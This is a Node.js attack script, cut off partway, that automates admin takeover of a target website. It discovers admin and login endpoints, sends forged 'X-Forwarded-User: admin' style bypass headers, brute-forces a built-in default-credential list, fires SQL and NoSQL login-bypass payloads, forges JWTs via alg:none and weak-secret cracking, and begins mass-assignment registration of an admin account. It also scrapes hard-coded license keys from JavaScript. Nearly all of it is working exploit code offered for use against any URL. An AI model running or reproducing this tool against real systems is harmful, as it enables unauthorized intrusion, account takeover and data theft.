#!/usr/bin/env node
// web_admin_takeover.mjs — 网站管理员权限接管全链路：资产/登录入口发现 → 默认口令 → SQLi/NoSQL 登录绕过 →
// JWT 伪造/弱密钥 → 未授权/bypass header 访问 → 注册 mass assignment → 会话验证 → 管理员数据/建号 → 报告
// 用法: node web_admin_takeover.mjs <http(s)://target> [--user admin] [--pass pass] [--wordlist creds.txt] [--cookie "s=x"] [--token JWT]
//       [--out admin-report.json] [--md admin-report.md] [--json] [--timeout 8000] [--max-paths 40] [--register-url URL] [--create-admin]
import { writeFileSync, readFileSync, existsSync } from "node:fs";
import { createHmac } from "node:crypto";

const argv = process.argv.slice(2);
function opt(name, def) { const i = argv.indexOf(name); return i >= 0 && argv[i + 1] !== undefined && !argv[i + 1].startsWith("--") ? argv[i + 1] : def; }
const BASE = argv.find((a) => /^https?:\/\//i.test(a));
if (!BASE && !argv.includes("--help")) { console.error("usage: node web_admin_takeover.mjs <http(s)://target> [--user admin] [--pass pass] [--wordlist creds.txt] [--cookie 's=x'] [--token JWT] [--register-url URL] [--out admin-report.json] [--md admin-report.md] [--json]"); process.exit(2); }
if (argv.includes("--help")) { console.log("web_admin_takeover: default creds / SQLi / NoSQL / JWT / unauth headers / mass assignment / admin dump"); process.exit(0); }
const TARGET = new URL(BASE).origin;
const START_URL = BASE;
const TIMEOUT = Number(opt("--timeout", "8000")) || 8000;
const MAX_PATHS = Number(opt("--max-paths", "40")) || 40;
const OUT = opt("--out", "admin-takeover-report.json");
const MD = opt("--md", "admin-takeover-report.md");
const JSON_MODE = argv.includes("--json");
const OPT_USER = String(opt("--user", "admin"));
const OPT_PASS = String(opt("--pass", ""));
const WORDLIST = opt("--wordlist", "");
const BASE_COOKIE = String(opt("--cookie", ""));
const BASE_TOKEN = String(opt("--token", ""));
const REGISTER_URL = opt("--register-url", "");
const CREATE_ADMIN = argv.includes("--create-admin");

const started = Date.now();
const report = { ok: true, tool: "web_admin_takeover", version: "3.3.0", target: TARGET, startUrl: START_URL, startedAt: new Date(started).toISOString(), discovered: { paths: [], loginEndpoints: [], forms: [], tech: [] }, steps: {}, findings: [], adminAccess: false, session: null, dump: null, errors: [] };
const findings = report.findings;
const addFinding = (f) => { findings.push(Object.assign({ time: new Date().toISOString() }, f)); };
const SAFE = new Set();

async function req(url, { method = "GET", headers = {}, body = undefined, redirect = "manual", timeout = TIMEOUT } = {}) {
  const ctl = new AbortController(); const t = setTimeout(() => ctl.abort(), timeout);
  try {
    const res = await fetch(url, { method, headers, body, redirect, signal: ctl.signal });
    const text = await res.text();
    let setCookies = [];
    try { setCookies = typeof res.headers.getSetCookie === "function" ? res.headers.getSetCookie() : (res.headers.get("set-cookie") ? [res.headers.get("set-cookie")] : []); } catch {}
    let json = null; try { json = JSON.parse(text); } catch {}
    return { status: res.status, headers: res.headers, text, json, setCookies, cookies: setCookies.map((c) => c.split(";")[0]).filter(Boolean), location: res.headers.get("location") || "" };
  } catch (e) { return { status: 0, headers: new Headers(), text: "", json: null, setCookies: [], cookies: [], location: "", error: String(e.message || e) }; }
  finally { clearTimeout(t); }
}
function cookieHeader(cookies) { return Array.isArray(cookies) ? cookies.join("; ") : String(cookies || ""); }
function mergeCookies(a, b) { const m = new Map(); for (const part of (cookieHeader(a) + "; " + cookieHeader(b)).split(/;\s*/)) { if (!part) continue; const i = part.indexOf("="); if (i > 0) m.set(part.slice(0, i), part.slice(i + 1)); } return [...m.entries()].map(([k, v]) => `${k}=${v}`).join("; "); }

const ADMIN_PATH_CANDIDATES = ["/admin", "/admin/", "/admin/login", "/admin/index", "/administrator", "/administrator/index.php", "/wp-admin/", "/wp-login.php", "/manager/html", "/manage", "/management", "/backend", "/backend/login", "/cpanel", "/dashboard", "/console", "/admin/dashboard", "/admin/home", "/admin/users", "/admin/settings", "/admin/system", "/admin/api", "/api/admin", "/api/v1/admin", "/api/admin/users", "/api/v1/admin/users", "/api/admin/dashboard", "/api/v1/users", "/api/users", "/api/v2/users", "/api/me", "/api/user/profile", "/api/auth/me", "/api/current-user", "/api/v1/admin/config", "/graphql", "/actuator", "/actuator/env", "/actuator/heapdump", "/swagger-ui.html", "/swagger/index.html", "/v2/api-docs", "/v3/api-docs"];
const LOGIN_HINTS = ["/login", "/admin/login", "/api/login", "/api/auth/login", "/api/v1/login", "/api/v1/auth/login", "/api/user/login", "/api/v2/login", "/user/login", "/signin", "/auth/login", "/manage/login", "/manager/login", "/wp-login.php", "/admin/login.php", "/login.php", "/index.php?r=site/login"];
const ADMIN_MARKERS = /(admin|administrator|管理后台|后台管理|系统管理|用户管理|权限管理|角色管理|管理员|dashboard|logout|退出登录|用户列表|操作日志|系统设置|控制台|site administration|user list|manage users)/i;
const LOGIN_MARKER = /(type\s*=\s*["']?password|登录|sign\s*in|login|忘记密码|忘记帐号)/i;
const FAIL_MARKER = /(invalid|incorrect|wrong|failed|error|失败|错误|不存在|密码错误|账号或密码|用户名或密码|登录失败)/i;
const OK_MARKER = /(access[_-]?token|"token"|refresh[_-]?token|isAdmin|is_admin|"role"\s*:\s*"admin"|dashboard|退出登录|logout|管理后台)/i;

function adminLike(r) {
  if (!r || r.status < 200 || r.status >= 400) return false;
  const ct = r.headers.get("content-type") || "";
  if (/json/i.test(ct) || r.json) {
    const s = JSON.stringify(r.json).slice(0, 4000);
    if (/(user|users|admin|role|permission|dashboard|config|system)[\s\S]{0,200}(admin|true|1)/i.test(s) && !/error|unauthorized|forbidden/i.test(s.slice(0, 200))) return true;
    if (Array.isArray(r.json) && r.json.length > 0) return true;
    if (r.json && (r.json.ok === true || r.json.success === true) && /(admin|users|role|dashboard|config)/i.test(s)) return true;
    return false;
  }
  if (LOGIN_MARKER.test(r.text) && /type\s*=\s*["']?password/i.test(r.text)) return false;
  return ADMIN_MARKERS.test(r.text.slice(0, 30000));
}
async function isAdminWithCookies(cookies, token) {
  const hdrs = { "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36" };
  if (cookies) hdrs.cookie = cookieHeader(cookies);
  if (token) hdrs.authorization = "Bearer " + token;
  for (const p of ["/admin", "/admin/dashboard", "/admin/users", "/api/admin", "/api/admin/users", "/api/v1/admin/users", "/api/me", "/api/auth/me", "/api/current-user", "/dashboard"]) {
    const r = await req(TARGET + p, { headers: hdrs });
    if (adminLike(r)) return { ok: true, path: p, status: r.status, snippet: r.text.slice(0, 300) };
  }
  return { ok: false };
}
function collectSession(r, extra = {}) {
  let cookies = mergeCookies(BASE_COOKIE, r.cookies || []);
  let token = BASE_TOKEN || extra.token || "";
  if (!token) {
    if (r.json) token = r.json.token || r.json.access_token || r.json.accessToken || r.json.data?.token || r.json.data?.access_token || r.json.jwt || "";
    if (!token) { const m = r.text.match(/"?(?:access[_-]?token|token|jwt)"?\s*[:=]\s*"([A-Za-z0-9._-]{20,})"/); if (m) token = m[1]; }
  }
  return { cookies, token };
}

// ---------- 1. recon admin paths / login forms ----------
async function recon() {
  const found = [];
  for (const p of ADMIN_PATH_CANDIDATES.slice(0, MAX_PATHS)) {
    const r = await req(TARGET + p);
    if (!r || r.status === 0) continue;
    const interesting = r.status === 200 || r.status === 301 || r.status === 302 || r.status === 401 || r.status === 403 || r.status === 500;
    if (!interesting) continue;
    const item = { path: p, status: r.status, location: r.location || "", adminLike: adminLike(r), loginForm: /<form\b/i.test(r.text || "") && /type\s*=\s*["']?password/i.test(r.text || ""), contentType: r.headers.get("content-type") || "", length: (r.text || "").length };
    if (item.adminLike || item.loginForm || r.status === 401 || r.status === 403 || /\/(admin|manage|manager|backend|console|dashboard|api\/admin|api\/v1\/admin)/i.test(p)) found.push(item);
    if (r.status === 200 && /<form\b/i.test(r.text || "")) {
      const inputs = [...r.text.matchAll(/<input\b[^>]*name=["']([^"']+)["'][^>]*>/gi)].map((m) => m[1]);
      const action = (r.text.match(/<form\b[^>]*action=["']([^"']+)["']/i) || [])[1] || p;
      if (inputs.some((n) => /pass|pwd/i.test(n))) report.discovered.forms.push({ page: p, action: new URL(action, TARGET + p).href, inputs, method: (/method=["']?post/i.test(r.text) ? "POST" : "GET") });
      const cardInputs = inputs.filter((n) => /card|license|licence|serial|cdkey|cdk|redeem|activation|code|key|激活|卡密|授权/i.test(n));
      const hasPassword = inputs.some((n) => /pass|pwd/i.test(n));
      if (cardInputs.length && !hasPassword) { report.discovered.cardForms.push({ page: p, action: new URL(action, TARGET + p).href, inputs, cardFields: cardInputs, method: "POST" }); for (const n of cardInputs) report.discovered.cardFields.push(n); report.discovered.cardEndpoints.push(new URL(action, TARGET + p).href); }
      if (!report.discovered.loginEndpoints.includes(new URL(action, TARGET + p).href)) report.discovered.loginEndpoints.push(new URL(action, TARGET + p).href);
    }
  }
  report.discovered.paths = found;
  for (const p of LOGIN_HINTS) if (!report.discovered.loginEndpoints.includes(TARGET + p)) report.discovered.loginEndpoints.push(TARGET + p);
  // tech fingerprint
  const home = await req(START_URL);
  const h = [home.headers.get("server") || "", home.headers.get("x-powered-by") || ""];
  if (/wp-content|wp-login/i.test(home.text)) h.push("wordpress");
  if (/csrfmiddlewaretoken/i.test(home.text)) h.push("django");
  if (/laravel|XSRF-TOKEN/i.test(home.text + (home.cookies || []).join(";"))) h.push("laravel");
  if (/__VIEWSTATE|ASP\.NET/i.test(home.text)) h.push("aspnet");
  if (/spring|JSESSIONID|Whitelabel/i.test(home.text + h.join(" "))) h.push("java-spring");
  report.discovered.tech = [...new Set(h.filter(Boolean))];
  // 首页 / 登录页的纯 HTML 表单（含卡密表单与账号密码表单）
  for (const pageUrl of [START_URL, TARGET + "/login", TARGET + "/admin/login"]) {
    let rr;
    try { rr = pageUrl === START_URL ? home : await req(pageUrl); } catch { continue; }
    if (!rr || rr.status !== 200 || !/<form\b/i.test(rr.text || "")) continue;
    const inputs = [...rr.text.matchAll(/<input\b[^>]*name=["']([^"']+)["'][^>]*>/gi)].map((m) => m[1]);
    const action = (rr.text.match(/<form\b[^>]*action=["']([^"']+)["']/i) || [])[1] || pageUrl;
    const full = new URL(action, pageUrl).href;
    const cardInputs = inputs.filter((n) => /card|license|licence|serial|cdkey|cdk|redeem|activation|code|key|激活|卡密|授权/i.test(n));
    const hasPassword = inputs.some((n) => /pass|pwd/i.test(n));
    if (cardInputs.length && !hasPassword) {
      if (!(report.discovered.cardForms || []).some((f) => f.action === full)) { report.discovered.cardForms = report.discovered.cardForms || []; report.discovered.cardForms.push({ page: pageUrl, action: full, inputs, cardFields: cardInputs, method: "POST" }); }
      report.discovered.cardEndpoints = report.discovered.cardEndpoints || []; if (!report.discovered.cardEndpoints.includes(full)) report.discovered.cardEndpoints.push(full);
      report.discovered.cardFields = report.discovered.cardFields || []; for (const n of cardInputs) if (!report.discovered.cardFields.includes(n)) report.discovered.cardFields.push(n);
    }
    if (hasPassword && !report.discovered.forms.some((f) => f.action === full)) {
      const f = parseForm(rr.text); report.discovered.forms.push({ page: pageUrl, action: full, inputs, userField: f.userField, passField: f.passField, method: "POST" });
      if (!report.discovered.loginEndpoints.includes(full)) report.discovered.loginEndpoints.push(full);
    }
  }
  // JS bundle / robots / sitemap 提取隐藏管理接口
  try {
    const adminPaths = new Set();
    const jsUrls = new Set();
    for (const m of (home.text || "").matchAll(/<script[^>]+src=["']([^"']+)["']/gi)) { try { const u = new URL(m[1], START_URL); if (u.origin === TARGET) jsUrls.add(u.href); } catch {} }
    for (const extraTxt of await Promise.all([req(TARGET + "/robots.txt"), req(TARGET + "/sitemap.xml")])) for (const m of (extraTxt.text || "").matchAll(/\/[a-zA-Z0-9_\-./?=&]*(?:admin|manage|console|dashboard|internal|private)[a-zA-Z0-9_\-./?=&]*/gi)) adminPaths.add(m[0]);
    let allBlob = home.text || "";
    for (const u of [...jsUrls].slice(0, 8)) { const r = await req(u); const jt = r.text || ""; allBlob += "\n" + jt; for (const m of jt.matchAll(/["'`](\/(?:api\/)?(?:v\d+\/)?(?:admin|administrator|manage|internal|private|console|dashboard)[a-zA-Z0-9_\-./?=&]*)["'`]/gi)) adminPaths.add(m[1]); }
    report.discovered.hiddenPaths = [...adminPaths].slice(0, 25);
    // 卡密/授权接口、字段、硬编码合法卡提取
    const cardEps = new Set(), cardFlds = new Set(), hardCards = new Set();
    for (const m of allBlob.matchAll(/["'`](\/(?:api\/)?[A-Za-z0-9_\-./]*(?:card|cardkey|license|licence|activate|activation|redeem|verify[_-]?card|vip|cdkey|cdk|auth[_-]?code)[A-Za-z0-9_\-./?=&:]*)/gi)) cardEps.add(m[1]);
    for (const m of allBlob.matchAll(/\b(card|cardKey|cardNo|cardCode|license|licenseKey|licence|serial|serialNo|cdkey|cdk|redeemCode|activationCode|authCode|code|key)\b\s*[:=]/g)) cardFlds.add(m[1]);
    for (const m of allBlob.matchAll(/["'`]([A-Z0-9]{4}(?:-[A-Z0-9]{4}){3}|[A-Z]{2,8}-[A-Z0-9]{4,}(?:-[A-Z0-9]{4,}){1,2})["'`]/g)) { const c = m[1]; if (!/X{4}/.test(c) && c !== "0000-0000-0000-0000") hardCards.add(c); }
    report.discovered.cardEndpoints = [...cardEps].slice(0, 20); report.discovered.cardFields = [...cardFlds].slice(0, 16); report.discovered.hardcodedCards = [...hardCards].slice(0, 20);
  } catch { report.discovered.hiddenPaths = []; report.discovered.cardEndpoints = []; report.discovered.cardFields = []; report.discovered.hardcodedCards = []; }
  if (!report.discovered.cardEndpoints) report.discovered.cardEndpoints = [];
  if (!report.discovered.cardFields) report.discovered.cardFields = [];
  if (!report.discovered.hardcodedCards) report.discovered.hardcodedCards = [];
  if (!report.discovered.cardForms) report.discovered.cardForms = [];
  report.steps.recon = { paths: found.length, forms: report.discovered.forms.length, loginCandidates: report.discovered.loginEndpoints.length, hiddenPaths: (report.discovered.hiddenPaths || []).length };
}

// ---------- 2. unauth + bypass headers ----------
const BYPASS_HEADERS = [
  { name: "X-Forwarded-For-127", headers: { "X-Forwarded-For": "127.0.0.1", "X-Real-IP": "127.0.0.1", "X-Originating-IP": "127.0.0.1" } },
  { name: "X-Forwarded-User-admin", headers: { "X-Forwarded-User": "admin", "X-Remote-User": "admin" } },
  { name: "X-Auth-Request-User", headers: { "X-Auth-Request-User": "admin", "X-Auth-Request-Email": "admin@localhost", "X-Forwarded-Preferred-Username": "admin", "X-Forwarded-Groups": "admins,admin" } },
  { name: "X-Authenticated-User", headers: { "X-Authenticated-User": "admin", "X-User": "admin", "X-Username": "admin" } },
  { name: "X-Role-admin", headers: { "X-Role": "admin", "X-Admin": "true", "X-User-Id": "1", "X-Authenticated": "true" } },
  { name: "X-Original-URL-admin", headers: { "X-Original-URL": "/admin", "X-Rewrite-URL": "/admin", "X-Forwarded-Prefix": "/admin" } },
  { name: "X-Custom-IP-Authorization", headers: { "X-Custom-IP-Authorization": "127.0.0.1", "X-Client-IP": "127.0.0.1", "Client-IP": "127.0.0.1", "True-Client-IP": "127.0.0.1", "CF-Connecting-IP": "127.0.0.1" } },
];
async function tryUnauthAndBypass() {
  const paths = report.discovered.paths.filter((x) => x.status === 401 || x.status === 403 || x.adminLike || /\/(admin|api\/admin|api\/v1\/admin|manage|management|dashboard)/i.test(x.path)).map((x) => x.path);
  const extra = ["/admin", "/admin/users", "/api/admin", "/api/admin/users", "/api/v1/admin", "/api/v1/admin/users", "/api/users", "/api/me", "/api/auth/me", "/actuator/env", "/actuator/heapdump", "/admin/system", "/admin/settings"];
  const list = [...new Set([...paths, ...extra])].slice(0, 28);
  let tried = 0;
  for (const p of list) {
    for (const bh of BYPASS_HEADERS) {
      tried += 1; const r = await req(TARGET + p, { headers: bh.headers });
      if (adminLike(r)) {
        addFinding({ type: "unauth-admin-bypass", severity: "critical", url: TARGET + p, bypass: bh.name, headers: bh.headers, status: r.status, evidence: r.text.slice(0, 300) });
        report.session = { cookies: BASE_COOKIE || "", token: BASE_TOKEN || "", via: "bypass-header:" + bh.name };
        report.adminAccess = true; return { ok: true, path: p, bypass: bh.name, status: r.status };
      }
    }
  }
  report.steps.unauthBypass = { tried };
  return { ok: false };
}

// ---------- 3. login attempts ----------
function parseForm(html) {
  const inputs = [...html.matchAll(/<input\b([^>]*)>/gi)].map((m) => { const a = m[1]; const name = (a.match(/name=["']([^"']+)["']/i) || [])[1]; const type = (a.match(/type=["']([^"']+)["']/i) || [])[1] || "text"; const value = (a.match(/value=["']([^"']*)["']/i) || [])[1] || ""; return { name, type, value }; }).filter((x) => x.name);
  const user = inputs.find((x) => /user|name|email|account|login|uid/i.test(x.name) && !/pass|pwd/i.test(x.name));
  const pass = inputs.find((x) => /pass|pwd/i.test(x.name) || x.type === "password");
  return { inputs, userField: user ? user.name : "username", passField: pass ? pass.name : "password" };
}
function formURLEncoded(data) { return new URLSearchParams(data).toString(); }
function looksLoggedIn(r) {
  if (!r || r.status === 0) return false;
  const sc = (r.cookies || []).length > 0 && !(r.cookies || []).every((c) => /^(?:expires|deleted)/i.test(c));
  const token = r.json && (r.json.token || r.json.access_token || r.json.accessToken || r.json.jwt || r.json.data?.token || r.json.data?.access_token);
  if (token) return true;
  if (r.status >= 300 && r.status < 400 && /(dashboard|admin|home|index|manage|console|backend)/i.test(r.location || "")) return true;
  if (r.status === 200 && !FAIL_MARKER.test((r.text || "").slice(0, 1000)) && OK_MARKER.test(r.text || "")) return true;
  return false;
}
async function attemptCred(endpoint, user, pass, kind, meta = {}) {
  let r;
  const ua = { "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126.0.0.0 Safari/537.36" };
  if (kind === "form" || kind === "sqli-form") {
    const body = formURLEncoded({ [meta.userField || "username"]: user, [meta.passField || "password"]: pass });
    r = await req(endpoint, { method: "POST", headers: { ...ua, "content-type": "application/x-www-form-urlencoded", ...(meta.csrf ? { cookie: meta.csrf } : {}) }, body });
  } else if (kind === "nosql" || kind === "nosql-form") {
    r = await req(endpoint, { method: "POST", headers: { ...ua, "content-type": "application/json" }, body: JSON.stringify({ [meta.userField || "username"]: { $ne: null }, [meta.passField || "password"]: { $ne: null } }) });
  } else {
    r = await req(endpoint, { method: "POST", headers: { ...ua, "content-type": "application/json" }, body: JSON.stringify({ [meta.userField || "username"]: user, [meta.passField || "password"]: pass }) });
  }
  if (!looksLoggedIn(r)) return { ok: false, r };
  const sess = collectSession(r, meta);
  const admin = await isAdminWithCookies(sess.cookies, sess.token);
  if (admin.ok) return { ok: true, r, sess, admin };
  // 即使当前不是 admin，会话仍可能低权限可越权；记录候选
  if (sess.cookies || sess.token) return { ok: false, partial: true, r, sess };
  return { ok: false, r };
}
async function tryLogin() {
  const attempts = [];
  // form discovery on home + login candidates
  const forms = [...report.discovered.forms];
  for (const ep of report.discovered.loginEndpoints.slice(0, 16)) {
    const r = await req(ep, { method: "GET" });
    if (r.status === 200 && /<form\b/i.test(r.text || "") && /type\s*=\s*["']?password/i.test(r.text || "")) {
      const f = parseForm(r.text); const action = (r.text.match(/<form\b[^>]*action=["']([^"']+)["']/i) || [])[1] || ep;
      const full = new URL(action, ep).href;
      if (!forms.some((x) => x.action === full)) forms.push({ page: ep, action: full, inputs: f.inputs.map((i) => i.name), userField: f.userField, passField: f.passField, method: "POST", csrfCookie: (r.cookies || []).join("; ") });
    }
  }
  // credential list
  const creds = new Set();
  if (OPT_PASS) creds.add(OPT_USER + ":" + OPT_PASS);
  const defaults = ["admin:admin", "admin:password", "admin:123456", "admin:admin123", "admin:admin888", "admin:12345678", "admin:P@ssw0rd", "admin:Admin@123", "administrator:administrator", "administrator:password", "root:root", "root:toor", "root:123456", "system:system", "manager:manager", "test:test", "guest:guest", "tomcat:tomcat", "tomcat:s3cret", "weblogic:weblogic", "weblogic:welcome1", "jenkins:jenkins", "phpmyadmin:root", "sa:sa", "operator:operator"];
  for (const d of defaults) creds.add(d);
  if (WORDLIST && existsSync(WORDLIST)) for (const line of readFileSync(WORDLIST, "utf8").split(/\r?\n/)) { const s = line.trim(); if (!s || s.startsWith("#")) continue; creds.add(s.includes(":") ? s : OPT_USER + ":" + s); }
  const credList = [...creds].slice(0, 120);
  // endpoints for JSON login
  const jsonEndpoints = [...new Set([...report.discovered.loginEndpoints.filter((x) => /\/api\//i.test(x)), ...LOGIN_HINTS.filter((x) => /\/api\//i.test(x) || x === "/login").map((x) => TARGET + x)])].slice(0, 10);
  const results = { defaultCreds: 0, sqli: 0, nosql: 0, total: 0, triedEndpoints: [] };
  // A. default creds against JSON endpoints
  for (const ep of jsonEndpoints) {
    for (const pair of credList) {
      const [u, p] = pair.split(":");
      results.total += 1;
      const a = await attemptCred(ep, u, p, "json");
      if (a.ok) {
        addFinding({ type: "default-credentials-admin", severity: "critical", url: ep, username: u, password: p, status: a.r.status, cookies: a.sess.cookies.slice(0, 120), token: a.sess.token ? a.sess.token.slice(0, 40) + "..." : "", adminCheck: a.admin.path });
        report.session = { cookies: a.sess.cookies, token: a.sess.token, via: "default-credentials", username: u, password: p }; report.adminAccess = true; results.defaultCreds += 1; results.triedEndpoints.push(ep); return { ok: true, via: "default-credentials", endpoint: ep };
      }
    }
    results.triedEndpoints.push(ep);
  }
  // B. form login default creds
  for (const f of forms.slice(0, 5)) {
    for (const pair of credList.slice(0, 50)) {
      const [u, p] = pair.split(":"); results.total += 1;
      const a = await attemptCred(f.action, u, p, "form", { userField: f.userField, passField: f.passField, csrfCookie: f.csrfCookie || "" });
      if (a.ok) {
        addFinding({ type: "default-credentials-admin-form", severity: "critical", url: f.action, username: u, password: p, status: a.r.status, cookies: a.sess.cookies.slice(0, 120), adminCheck: a.admin.path });
        report.session = { cookies: a.sess.cookies, token: a.sess.token, via: "default-credentials-form", username: u, password: p }; report.adminAccess = true; results.defaultCreds += 1; return { ok: true, via: "default-credentials-form", endpoint: f.action };
      }
    }
  }
  // C. SQL injection login bypass (JSON endpoints + forms)
  const sqliPayloads = ["admin' -- -", "admin'--", "admin' #", "admin'/*", "' OR '1'='1' -- -", "' OR 1=1-- -", "' OR 1=1#", "' OR 1=1 LIMIT 1-- -", "\" OR \"1\"=\"1", "admin\" -- -", "') OR ('1'='1", "') OR 1=1-- -", "' or ''='", "admin' OR '1'='1"];
  const sqliPasswords = ["x", "admin' -- -", "' OR '1'='1' -- -", "' OR 1=1-- -", "x' OR '1'='1"];
  for (const ep of jsonEndpoints.slice(0, 6)) {
    for (const payload of sqliPayloads) {
      results.total += 1;
      const a = await attemptCred(ep, payload, "x", "sqli-json");
      if (a.ok) { addFinding({ type: "sqli-login-bypass-admin", severity: "critical", url: ep, payload, status: a.r.status, cookies: a.sess.cookies.slice(0, 120), adminCheck: a.admin.path }); report.session = { cookies: a.sess.cookies, token: a.sess.token, via: "sqli-login-bypass", payload }; report.adminAccess = true; results.sqli += 1; return { ok: true, via: "sqli-login-bypass", endpoint: ep }; }
    }
    for (const payload of sqliPasswords) {
      results.total += 1;
      const a = await attemptCred(ep, OPT_USER, payload, "sqli-json");
      if (a.ok) { addFinding({ type: "sqli-login-bypass-admin", severity: "critical", url: ep, username: OPT_USER, payload, status: a.r.status, cookies: a.sess.cookies.slice(0, 120), adminCheck: a.admin.path }); report.session = { cookies: a.sess.cookies, token: a.sess.token, via: "sqli-login-bypass", payload }; report.adminAccess = true; results.sqli += 1; return { ok: true, via: "sqli-login-bypass", endpoint: ep }; }
    }
  }
  for (const f of forms.slice(0, 5)) {
    for (const payload of sqliPayloads) {
      results.total += 1;
      const a = await attemptCred(f.action, payload, "x", "sqli-form", { userField: f.userField, passField: f.passField, csrfCookie: f.csrfCookie || "" });
      if (a.ok) { addFinding({ type: "sqli-login-bypass-admin-form", severity: "critical", url: f.action, payload, status: a.r.status, cookies: a.sess.cookies.slice(0, 120), adminCheck: a.admin.path }); report.session = { cookies: a.sess.cookies, token: a.sess.token, via: "sqli-login-bypass-form", payload }; report.adminAccess = true; results.sqli += 1; return { ok: true, via: "sqli-login-bypass-form", endpoint: f.action }; }
    }
    for (const pp of sqliPasswords) {
      results.total += 1;
      const a = await attemptCred(f.action, OPT_USER, pp, "sqli-form", { userField: f.userField, passField: f.passField, csrfCookie: f.csrfCookie || "" });
      if (a.ok) { addFinding({ type: "sqli-login-bypass-admin-form", severity: "critical", url: f.action, username: OPT_USER, payload: pp, status: a.r.status, cookies: a.sess.cookies.slice(0, 120), adminCheck: a.admin.path }); report.session = { cookies: a.sess.cookies, token: a.sess.token, via: "sqli-login-bypass-form", payload: pp }; report.adminAccess = true; results.sqli += 1; return { ok: true, via: "sqli-login-bypass-form", endpoint: f.action }; }
    }
  }
  // D. NoSQL login bypass (JSON)
  const nosqlPayloads = [
    { "username": { "$ne": null }, "password": { "$ne": null } },
    { "username": { "$gt": "" }, "password": { "$gt": "" } },
    { "username": "admin", "password": { "$ne": null } },
    { "username": { "$regex": "^admin" }, "password": { "$ne": "" } },
    { "username": { "$ne": "x" }, "password": { "$ne": "x" } },
    { "user": { "$ne": null }, "pass": { "$ne": null } }
  ];
  for (const ep of jsonEndpoints.slice(0, 8)) {
    for (const payload of nosqlPayloads) {
      results.total += 1;
      const r = await req(ep, { method: "POST", headers: { "content-type": "application/json", "user-agent": "Mozilla/5.0" }, body: JSON.stringify(payload) });
      if (looksLoggedIn(r)) {
        const sess = collectSession(r); const admin = await isAdminWithCookies(sess.cookies, sess.token);
        if (admin.ok) { addFinding({ type: "nosql-login-bypass-admin", severity: "critical", url: ep, payload, status: r.status, cookies: sess.cookies.slice(0, 120), adminCheck: admin.path }); report.session = { cookies: sess.cookies, token: sess.token, via: "nosql-login-bypass", payload }; report.adminAccess = true; results.nosql += 1; return { ok: true, via: "nosql-login-bypass", endpoint: ep }; }
      }
    }
  }
  report.steps.login = results;
  return { ok: false };
}

// ---------- 4. JWT attacks ----------
function b64url(buf) { return Buffer.from(buf).toString("base64").replace(/=/g, "").replace(/\+/g, "-").replace(/\//g, "_"); }
function jwtDecode(tok) { try { const p = String(tok).split("."); return { header: JSON.parse(Buffer.from(p[0], "base64url").toString("utf8")), payload: JSON.parse(Buffer.from(p[1], "base64url").toString("utf8")), parts: p }; } catch { return null; } }
async function tryJwt() {
  const sources = [];
  if (BASE_TOKEN) sources.push(BASE_TOKEN);
  if (report.session && report.session.token) sources.push(report.session.token);
  // harvest tokens from responses? re-fetch home/login
  const home = await req(START_URL);
  const m = home.text.match(/eyJ[a-zA-Z0-9_-]{8,}\.[a-zA-Z0-9_-]{8,}\.[a-zA-Z0-9_-]{0,}/); if (m) sources.push(m[0]);
  if (!sources.length) { report.steps.jwt = { tried: 0 }; return { ok: false }; }
  const secrets = ["secret", "jwtsecret", "jwt_secret", "your-256-bit-secret", "changeme", "admin", "password", "123456", "key", "secretkey", "super-secret", "dsh-genie", "dev-secret", "test"];
  let tried = 0;
  for (const tok of [...new Set(sources)].slice(0, 4)) {
    const dec = jwtDecode(tok); if (!dec || !dec.parts || dec.parts.length !== 3) continue;
    const adminPayloads = [];
    for (const mod of [{ role: "admin", isAdmin: true, is_admin: true, admin: true }, { sub: "admin", uid: 1, userId: 1, id: 1, role: "admin", isAdmin: true }, { username: "admin", user: "admin", role: "admin", permissions: ["*"], isAdmin: true }]) adminPayloads.push({ ...dec.payload, ...mod });
    // alg none
    for (const payload of adminPayloads) {
      tried += 1;
      const h = b64url(JSON.stringify({ ...dec.header, alg: "none", typ: dec.header.typ || "JWT" })); const p = b64url(JSON.stringify(payload));
      for (const candidate of [`${h}.${p}.`, `${h}.${p}`]) {
        const admin = await isAdminWithCookies(mergeCookies(BASE_COOKIE, report.session?.cookies || ""), candidate);
        if (admin.ok) { addFinding({ type: "jwt-alg-none", severity: "critical", url: TARGET, token: candidate.slice(0, 120) + "...", adminCheck: admin.path, status: admin.status }); report.session = { cookies: mergeCookies(BASE_COOKIE, report.session?.cookies || ""), token: candidate, via: "jwt-alg-none" }; report.adminAccess = true; report.steps.jwt = { tried, alg: "none" }; return { ok: true, via: "jwt-alg-none" }; }
      }
    }
    // weak HS256 secret
    if (/^HS(256|384|512)$/i.test(dec.header.alg || "")) {
      const signingInput = `${dec.parts[0]}.${dec.parts[1]}`; const sig = dec.parts[2];
      for (const sec of secrets) {
        tried += 1; const hashAlg = dec.header.alg.toLowerCase().replace("hs", "sha");
        const expected = b64url(createHmac(hashAlg, sec).update(signingInput).digest());
        if (expected === sig) {
          const payload = { ...dec.payload, role: "admin", isAdmin: true, is_admin: true, admin: true, sub: "admin", uid: 1, userId: 1 };
          const nt = `${b64url(JSON.stringify({ ...dec.header, alg: dec.header.alg }))}.${b64url(JSON.stringify(payload))}`;
          const forged = `${nt}.${b64url(createHmac(hashAlg, sec).update(nt).digest())}`;
          const admin = await isAdminWithCookies(mergeCookies(BASE_COOKIE, report.session?.cookies || ""), forged);
          addFinding({ type: "jwt-weak-secret", severity: "critical", url: TARGET, secret: sec, adminCheck: admin.ok ? admin.path : null, status: admin.ok ? admin.status : null });
          if (admin.ok) { report.session = { cookies: mergeCookies(BASE_COOKIE, report.session?.cookies || ""), token: forged, via: "jwt-weak-secret", secret: sec }; report.adminAccess = true; report.steps.jwt = { tried, secret: sec }; return { ok: true, via: "jwt-weak-secret" }; }
        }
      }
    }
  }
  report.steps.jwt = { tried };
  return { ok: false };
}

// ---------- 5. mass assignment register + session/IDOR checks ----------
async function tryMassAssignment() {
  const candidates = [REGISTER_URL, "/api/register", "/api/auth/register", "/api/v1/register", "/api/signup", "/register", "/api/user/register"].filter(Boolean).map((x) => new URL(x, TARGET).href);
  const user = "gnadmin" + Math.floor(Math.random() * 9000 + 1000); const pass = "Adm1n@" + Math.floor(Math.random() * 900000 + 100000);
  let tried = 0;
  for (const ep of candidates) {
    const payloads = [
      { username: user, password: pass, role: "admin", isAdmin: true, is_admin: 1, admin: 1 },
      { user: user, pass, role: "admin", isAdmin: true },
